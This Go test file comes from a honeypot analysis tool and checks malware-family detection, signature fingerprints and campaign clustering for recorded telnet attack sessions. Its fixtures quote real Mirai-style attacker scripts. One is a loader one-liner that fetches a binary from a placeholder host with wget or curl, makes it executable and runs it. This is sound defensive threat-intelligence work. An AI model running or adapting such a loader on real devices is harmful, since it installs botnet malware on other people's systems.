// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package analyse

import (
	"regexp"
	"strings"
	"testing"

	"github.com/CyberMind-FR/secubox-deb/secubox-sas-telnet/internal/journal"
)

// Scripts RÉELS relevés sur gk2 le 06/12 (#4457), adresses remplacées par des adresses de documentation (RFC 5737).
var scriptFDPTOP = []string{"start", "enable", "config terminal", "system", "linuxshell", "su", "shell", "sh",
	`>/var/run/.x&&cd /var/run;>/mnt/.x&&cd /mnt;>/usr/.x&&cd /usr;>/dev/.x&&cd /dev;>/dev/shm/.x&&cd /dev/shm;>/tmp/.x&&cd /tmp;>/var/.x&&cd /var;/bin/busybox echo -e '\x46\x44\x50\x54\x4f\x50'`,
	`/bin/busybox wget;/bin/busybox echo -ne '\x46\x44\x50\x54\x4f\x50'`,
	`>/var/run/.x&&cd /var/run;>/mnt/.x&&cd /mnt;>/usr/.x&&cd /usr;>/dev/.x&&cd /dev;>/dev/shm/.x&&cd /dev/shm;>/tmp/.x&&cd /tmp;>/var/.x&&cd /var;rm -rf i;wget http://HOTE:43689/i ||curl -O http://HOTE:43689/i ||/bin/busybox wget http://HOTE:43689/i;chmod 777 i ||(cp /bin/ls ii;cat i>ii &&rm i;cp ii i;rm ii);./i;/bin/busybox echo -e '\x50\x4b\x58\x4a\x4b\x54\x47\x54'`,
}

func avecHote(cmds []string, h string) []string {
	out := make([]string, len(cmds))
	for i, c := range cmds {
		out[i] = strings.ReplaceAll(c, "HOTE", h)
	}
	return out
}

var scriptMiraiClassique = []string{"enable", "system", "shell", "sh", "/bin/busybox ECCHI",
	`/bin/busybox echo -e '\x6b\x61\x6d\x69/dev' > /dev/.nippon; /bin/busybox cat /dev/.nippon; /bin/busybox rm /dev/.nippon`}

func TestSignaturesTable(t *testing.T) {
	cas := []struct {
		nom       string
		cmds      []string
		famille   string
		marqueurs []string
	}{
		{"scanner FDPTOP (gk2)", avecHote(scriptFDPTOP, "192.0.2.10"), "inconnue", []string{"FDPTOP", "PKXJKTGT"}},
		{"sonde arithmétique (gk2)", []string{"echo QZ9$((3+4))"}, "inconnue", nil},
		{"Mirai classique", scriptMiraiClassique, "Mirai", []string{"kami", "ECCHI"}},
	}
	for _, c := range cas {
		m := Marqueurs(c.cmds)
		for _, x := range c.marqueurs {
			if !contient(m, x) {
				t.Errorf("%s : marqueur %s absent de %v", c.nom, x, m)
			}
		}
		f, just := FamilleJustifiee(c.cmds, m)
		if f != c.famille {
			t.Errorf("%s : famille %s, attendu %s", c.nom, f, c.famille)
		}
		if f != "inconnue" && len(just) == 0 {
			t.Errorf("%s : famille sans justification", c.nom)
		}
	}
	// Même script depuis un autre chargeur et d'autres noms : même empreinte ; script différent : autre empreinte.
	a := EmpreinteSignature(avecHote(scriptFDPTOP, "192.0.2.10"))
	b := EmpreinteSignature(avecHote(scriptFDPTOP, "198.51.100.20"))
	if a == "" || a != b {
		t.Fatalf("empreinte instable : %s / %s", a, b)
	}
	if a == EmpreinteSignature(scriptMiraiClassique) {
		t.Fatal("deux scripts différents, même empreinte")
	}
}

func sess(id, src, debut string, cmds []string, user string) Session {
	s := Session{ID: id, Src: src, Debut: debut, Commandes: cmds, Accepte: true,
		Essais: []Essai{{Utilisateur: user, MotDePasse: "x", Accepte: true}}}
	for _, c := range cmds {
		for _, u := range reURLComplete.FindAllString(c, -1) {
			s.IoC = append(s.IoC, journal.IoC{Genre: "url", Valeur: u})
		}
	}
	s.Campagne = Empreinte(cmds)
	return s
}

func TestSignaturesRegroupementRattachementIndicateur(t *testing.T) {
	ss := []Session{
		sess("20261206T084944Z-e44b4352f8be", "203.0.113.1", "2026-12-06T08:49:44Z", avecHote(scriptFDPTOP, "192.0.2.10"), "keomeo"),
		sess("20261206T085000Z-aaaaaaaaaaaa", "203.0.113.2", "2026-12-06T08:50:00Z", avecHote(scriptFDPTOP, "192.0.2.10"), "root"),
		sess("20261206T085100Z-bbbbbbbbbbbb", "198.51.100.3", "2026-12-06T08:51:00Z", avecHote(scriptFDPTOP, "192.0.2.10"), "admin"),
		// Le chargeur lui-même se présente une heure plus tard : rattaché à la signature qui l'a signalé.
		sess("20261206T095000Z-cccccccccccc", "192.0.2.10", "2026-12-06T09:50:00Z", []string{"sh"}, "root"),
		{ID: "20261206T055855Z-117da4ba9f65", Src: "10.231.23.1", Debut: "2026-12-06T05:58:55Z", Test: true, Commandes: scriptMiraiClassique},
	}
	r := Construire(ss, nil)
	if len(r.Signatures) != 2 {
		t.Fatalf("signatures : %d (essai exclu attendu)", len(r.Signatures))
	}
	g := r.Signatures[0]
	if g.Sessions != 3 || g.Reseaux24 != 2 || len(g.Sources) != 3 || len(g.Identifiants) != 3 || !contient(g.Chargeurs, "192.0.2.10:43689") {
		t.Fatalf("signature mal agrégée : %+v", g)
	}
	var rattache bool
	for _, s := range r.Sessions {
		if s.ID == "20261206T095000Z-cccccccccccc" {
			rattache = s.Rattachement == g.Empreinte
		}
	}
	if !rattache {
		t.Fatal("chargeur non rattaché à la signature")
	}
	var ind *Indicateur
	for i := range r.Indicateurs {
		if r.Indicateurs[i].Genre == "signature" && r.Indicateurs[i].Valeur == g.Empreinte {
			ind = &r.Indicateurs[i]
		}
	}
	if ind == nil || ind.Etat != "propose" || ind.Sources != 3 {
		t.Fatalf("indicateur de signature : %+v", ind)
	}
}

var reURLComplete = regexp.MustCompile(`https?://[^\s;'"|)]+`)
